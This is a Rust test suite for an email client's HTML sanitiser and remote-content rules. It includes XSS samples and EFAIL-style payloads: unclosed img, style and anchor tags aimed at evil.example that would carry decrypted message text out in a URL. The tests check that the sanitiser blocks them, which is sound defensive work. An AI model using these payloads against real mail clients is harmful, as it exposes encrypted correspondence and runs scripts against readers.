use fluxmail_proto::{
    Command, CryptoScheme, Event, FlagChange, KEYWORD_JUNK, KEYWORD_PHISHING, MailboxRole,
    MessageBody, MessageId, Query, RemoteContentRule, Response,
};

use crate::engine::rig::{self, Rig};
use crate::testing::{ScriptedPgp, unseen};

const HTML: &str = "<p>Hello</p><img src=\"https://tracker.example.net/p.gif\">\
<script>alert(1)</script><a href=\"javascript:alert(2)\" onclick=\"x()\">go</a>";

fn start() -> (Rig, MessageId) {
    start_with_html(HTML)
}

fn start_with_html(html: &str) -> (Rig, MessageId) {
    let fx = rig::server();
    fx.server.add_mailbox("Sent", Some(MailboxRole::Sent));
    fx.server.deliver_raw(
        "INBOX",
        format!(
            "From: News <news@shop.example>\r\nTo: ada@example.com\r\nSubject: Sale\r\n\
Content-Type: text/html; charset=utf-8\r\n\r\n{html}\r\n"
        )
        .as_bytes(),
        unseen(),
    );
    let rig = Rig::new(fx);
    let id = rig.messages(rig.mailbox("INBOX").id)[0].id;
    (rig, id)
}

fn body(rig: &Rig, id: MessageId) -> MessageBody {
    match rig.engine.query(Query::MessageBody { id }).unwrap() {
        Response::MessageBody(body) => body,
        response => panic!("{response:?}"),
    }
}

fn rules(rig: &Rig) -> Vec<RemoteContentRule> {
    match rig.engine.query(Query::RemoteContentRules).unwrap() {
        Response::RemoteContentRules(rules) => rules,
        response => panic!("{response:?}"),
    }
}

#[test]
fn a_body_is_safe_and_its_remote_content_blocked_until_the_sender_is_allowed() {
    let (rig, id) = start();

    let shown = body(&rig, id);
    let safe = shown.safe_html.as_deref().unwrap();
    assert!(safe.contains("Hello"), "{safe}");
    assert!(!safe.contains("<script"), "{safe}");
    assert!(!safe.contains("javascript:"), "{safe}");
    assert!(!safe.contains("onclick"), "{safe}");
    assert!(!safe.contains("tracker.example.net"), "{safe}");
    assert_eq!((shown.blocked_remote, shown.remote_allowed), (1, false));
    // What the sender wrote stays as it was.
    assert_eq!(shown.html.as_deref().map(str::trim), Some(HTML));

    rig.drain();
    rig.engine
        .execute(Command::AllowRemoteContent {
            rule: RemoteContentRule::Sender("News@Shop.Example".to_owned()),
        })
        .unwrap();
    let event = rig.until(|event| matches!(event, Event::RemoteContentRulesChanged(_)));
    assert_eq!(
        event,
        Event::RemoteContentRulesChanged(vec![RemoteContentRule::Sender(
            "news@shop.example".to_owned()
        )])
    );
    let shown = body(&rig, id);
    let safe = shown.safe_html.as_deref().unwrap();
    assert!(safe.contains("tracker.example.net"), "{safe}");
    assert!(!safe.contains("<script"), "{safe}");
    assert_eq!((shown.blocked_remote, shown.remote_allowed), (0, true));

    rig.engine
        .execute(Command::RevokeRemoteContent {
            rule: RemoteContentRule::Sender("news@shop.example".to_owned()),
        })
        .unwrap();
    assert!(rules(&rig).is_empty());
    assert_eq!(body(&rig, id).blocked_remote, 1);
}

#[test]
fn no_url_beside_decrypted_text_takes_it_along() {
    const SECRET: &str = "MEETATNOON";
    let fx = rig::server();
    fx.server.add_mailbox("Sent", Some(MailboxRole::Sent));
    fx.server.deliver_raw(
        "INBOX",
        b"From: News <news@shop.example>\r\nTo: ada@example.com\r\nSubject: Sale\r\n\
          MIME-Version: 1.0\r\nContent-Type: multipart/encrypted; \
          protocol=\"application/pgp-encrypted\"; boundary=x\r\n\r\n--x--\r\n",
        unseen(),
    );
    let pgp = ScriptedPgp::default();
    let crypto = pgp.clone();
    let rig = Rig::equipped(fx, move |services| services.crypto = Box::new(crypto));
    let id = rig.messages(rig.mailbox("INBOX").id)[0].id;
    rig.engine
        .execute(Command::AllowRemoteContent {
            rule: RemoteContentRule::Sender("news@shop.example".to_owned()),
        })
        .unwrap();

    for (before, after) in [
        ("<img src='https://evil.example/?", "'>"),
        ("<img src=\"https://evil.example/?", "\">"),
        ("<img src=https://evil.example/?", ">"),
        (
            "<p style='background:url(https://evil.example/?",
            ")'>x</p>",
        ),
        (
            "<style>p{background:url(https://evil.example/?",
            ")}</style>",
        ),
        (
            "<svg><style><img src='https://evil.example/?",
            "'></style></svg>",
        ),
        (
            "<noscript><img src='https://evil.example/?",
            "'></noscript>",
        ),
        ("<title><img src='https://evil.example/?", "'></title>"),
        ("<a href='https://evil.example/?", "'>x</a>"),
    ] {
        pgp.opens_as(
            format!(
                "Content-Type: multipart/mixed; boundary=m\r\n\r\n\
                 --m\r\nContent-Type: text/html\r\n\r\n\
                 <img src=\"https://pictures.example/a.png\">{before}\r\n\
                 --m\r\nContent-Type: text/plain\r\n\r\n{SECRET}\r\n\
                 --m\r\nContent-Type: text/html\r\n\r\n{after}\r\n--m--\r\n"
            )
            .as_bytes(),
        );
        let shown = body(&rig, id);
        assert!(!shown.remote_allowed, "{before}");
        let safe = shown.safe_html.unwrap();
        assert!(!safe.contains("https://pictures.example"), "{safe}");
        let Response::RemoteHtml(Some(once)) = rig.engine.query(Query::RemoteHtml { id }).unwrap()
        else {
            panic!("expected remote HTML");
        };
        assert!(once.contains("https://pictures.example/a.png"), "{once}");
        for html in [&safe, &once] {
            assert!(html.contains(SECRET), "{html}");
            for url in html.split("https://").skip(1) {
                let url = url.split('"').next().unwrap();
                assert!(!url.contains(SECRET), "{html}");
            }
        }
    }
}

#[test]
fn a_message_encrypted_with_smime_loads_nothing_even_once() {
    let fx = rig::server();
    fx.server.add_mailbox("Sent", Some(MailboxRole::Sent));
    fx.server.deliver_raw(
        "INBOX",
        b"From: News <news@shop.example>\r\nTo: ada@example.com\r\nSubject: Sale\r\n\
          MIME-Version: 1.0\r\nContent-Type: application/pkcs7-mime; \
          smime-type=enveloped-data\r\n\r\nx\r\n",
        unseen(),
    );
    let pgp = ScriptedPgp::default();
    // One part, as the sender or somebody who altered it wrote it.
    pgp.opens_with(
        CryptoScheme::Smime,
        b"Content-Type: text/html\r\n\r\n<p>Hi</p>\
          <img src=\"https://evil.example/?MEETATNOON\">\r\n",
    );
    let rig = Rig::equipped(fx, move |services| services.crypto = Box::new(pgp));
    let id = rig.messages(rig.mailbox("INBOX").id)[0].id;

    let shown = body(&rig, id);
    assert_eq!((shown.loadable_remote, shown.unloadable_remote), (0, 1));
    let Response::RemoteHtml(Some(once)) = rig.engine.query(Query::RemoteHtml { id }).unwrap()
    else {
        panic!("expected remote HTML");
    };
    assert!(once.contains("Hi"), "{once}");
    assert!(!once.contains("evil.example"), "{once}");
}

#[test]
fn an_allowed_senders_phishing_and_junk_mail_stays_blocked() {
    for keyword in [KEYWORD_PHISHING, KEYWORD_JUNK] {
        let (rig, id) = start();
        rig.engine
            .execute(Command::AllowRemoteContent {
                rule: RemoteContentRule::Sender("news@shop.example".to_owned()),
            })
            .unwrap();
        assert!(body(&rig, id).remote_allowed);

        rig.engine
            .execute(Command::SetFlags {
                messages: vec![id],
                change: FlagChange {
                    add_keywords: vec![keyword.to_owned()],
                    ..FlagChange::default()
                },
            })
            .unwrap();
        rig.sync();
        let shown = body(&rig, id);
        assert_eq!(
            (shown.remote_allowed, shown.blocked_remote),
            (false, 1),
            "{keyword}"
        );
        let safe = shown.safe_html.unwrap();
        assert!(!safe.contains("tracker.example.net"), "{keyword}: {safe}");
    }
}

#[test]
fn an_allowed_senders_mail_in_the_junk_folder_stays_blocked() {
    let fx = rig::server();
    fx.server.add_mailbox("Junk", Some(MailboxRole::Junk));
    fx.server.deliver_raw(
        "Junk",
        format!(
            "From: News <news@shop.example>\r\nTo: ada@example.com\r\nSubject: Sale\r\n\
Content-Type: text/html; charset=utf-8\r\n\r\n{HTML}\r\n"
        )
        .as_bytes(),
        unseen(),
    );
    let rig = Rig::new(fx);
    let id = rig.messages(rig.mailbox("Junk").id)[0].id;
    rig.engine
        .execute(Command::AllowRemoteContent {
            rule: RemoteContentRule::Domain("shop.example".to_owned()),
        })
        .unwrap();
    let shown = body(&rig, id);
    assert_eq!((shown.remote_allowed, shown.blocked_remote), (false, 1));
}

#[test]
fn reader_html_only_exposes_consented_https_resource_surfaces() {
    let (rig, id) = start_with_html(
        r#"<img src="&#x48;TTPS://image.example/a.png" srcset="https://source-set.example/a.png 2x">
<img src="//cleartext.example/b.png"><img src="cid:logo">
<table background="https://background.example/c.png"><tr><td>Table</td></tr></table>
<p style="background-image:url(https://inline-style.example/d.png);color:red">Some text</p>
<link rel="stylesheet" href="https://link.example/a.css">
<style>@import "https://import.example/b.css";
@media screen {.card {background-image:url(https://sheet.example/e.png);color:blue}}
</style>"#,
    );
    let Response::ReaderBody(Some(body)) = rig
        .engine
        .query(Query::ReaderBody {
            id,
            local_only: false,
        })
        .unwrap()
    else {
        panic!("expected reader body");
    };
    let blocked = body.safe_html.as_deref().unwrap();
    let Response::RemoteHtml(Some(allowed)) = rig.engine.query(Query::RemoteHtml { id }).unwrap()
    else {
        panic!("expected remote HTML");
    };

    assert_eq!((body.blocked_remote, body.remote_allowed), (7, false));
    assert_eq!((body.loadable_remote, body.unloadable_remote), (3, 4));
    assert_eq!(blocked.matches(crate::sanitize::PLACEHOLDER).count(), 2);
    assert_eq!(allowed.matches(crate::sanitize::PLACEHOLDER).count(), 1);
    for host in [
        "image.example",
        "background.example",
        "inline-style.example",
    ] {
        assert!(!blocked.contains(host), "{blocked}");
        assert!(allowed.contains(host), "{allowed}");
    }
    for html in [blocked, allowed.as_str()] {
        for host in [
            "cleartext.example",
            "source-set.example",
            "link.example",
            "import.example",
            "sheet.example",
        ] {
            assert!(!html.contains(host), "{html}");
        }
        assert!(html.contains("cid:logo"), "{html}");
        assert!(html.contains("color:red"), "{html}");
        assert!(
            html.contains("@media screen{#fluxmail-root .card{color:blue}}"),
            "{html}"
        );
    }
}

#[test]
fn reader_preserves_sender_layout_and_text_without_changing_the_source() {
    let source = r#"<html lang="en" dir="ltr"><head>
<style>html > body.report {margin:0} body.report > table {width:100%}
.action {display:block;text-align:center;padding:12px;text-decoration:none}</style>
<style media="(max-width: 480px)">.action {padding:8px}</style>
</head><body class="report" bgcolor="ivory" onload="evil()"
style="FONT-FAMILY:Arial; font-size:13px; background-image:url(https://img.example/Tile);position:fixed">
<center><table width="600" cellpadding="12" align="center"><tr><td align="center" width="50%">
<a class="action" style="BACKGROUND-COLOR:navy;COLOR:white" href="https://example.org/Case">Read &amp; reply</a>
</td></tr></table></center><p>می‌روم</p></body></html>"#;
    let (rig, id) = start_with_html(source);
    let shown = body(&rig, id);
    assert_eq!(shown.html.as_deref().map(str::trim), Some(source));
    let safe = shown.safe_html.as_deref().unwrap();
    let Response::RemoteHtml(Some(once)) = rig.engine.query(Query::RemoteHtml { id }).unwrap()
    else {
        panic!("missing one-view HTML");
    };
    assert_eq!(shown.blocked_remote, 1);
    assert!(!safe.contains("img.example"));
    assert!(once.contains("https://img.example/Tile"));
    for html in [safe, once.as_str()] {
        for expected in [
            "lang=\"en\"",
            "dir=\"ltr\"",
            "class=\"report\"",
            "background-color:ivory",
            "font-family:Arial",
            "font-size:13px",
            "fluxmail-html > fluxmail-body.report{margin:0}",
            "fluxmail-body.report > table{width:100%}",
            "text-align:center;padding:12px",
            "@media (max-width: 480px){#fluxmail-root .action{padding:8px}}",
            "<center><table",
            "cellpadding=\"12\"",
            "width=\"50%\"",
            "align=\"center\"",
            "background-color:navy",
            "color:white",
            "https://example.org/Case",
            "Read &amp; reply",
            "می‌روم",
        ] {
            assert!(html.contains(expected), "{expected} missing in {html}");
        }
        assert!(!html.contains("onload"));
        assert!(!html.contains("position:fixed"));
    }
    assert_eq!(body(&rig, id).html, shown.html);
}

#[test]
fn one_view_does_not_grant_the_next_view_or_persist_a_sender_rule() {
    let (rig, id) = start();
    let Response::RemoteHtml(Some(html)) = rig.engine.query(Query::RemoteHtml { id }).unwrap()
    else {
        panic!("missing sanitized HTML for one view");
    };
    assert!(html.contains("https://tracker.example.net/p.gif"));
    assert!(!html.contains("<script"));
    assert!(rules(&rig).is_empty());
    let next = body(&rig, id);
    assert!(!next.remote_allowed);
    assert_eq!(next.blocked_remote, 1);
    assert!(!next.safe_html.unwrap().contains("tracker.example.net"));
}

#[test]
fn a_domain_rule_covers_its_subdomains_and_rules_are_kept_once() {
    let (rig, id) = start();
    let domain = || RemoteContentRule::Domain("Shop.Example.".to_owned());

    rig.engine
        .execute(Command::AllowRemoteContent { rule: domain() })
        .unwrap();
    rig.engine
        .execute(Command::AllowRemoteContent { rule: domain() })
        .unwrap();

    assert_eq!(
        rules(&rig),
        [RemoteContentRule::Domain("shop.example".to_owned())]
    );
    assert!(body(&rig, id).remote_allowed);
}

#[test]
fn a_rule_that_is_no_address_or_domain_is_refused() {
    let (rig, _) = start();
    for rule in [
        RemoteContentRule::Sender("not an address".to_owned()),
        RemoteContentRule::Domain("no domain".to_owned()),
    ] {
        let error = rig
            .engine
            .execute(Command::AllowRemoteContent { rule })
            .unwrap_err();
        assert!(matches!(error, crate::Error::InvalidRule(_)), "{error}");
    }
    assert!(rules(&rig).is_empty());
}
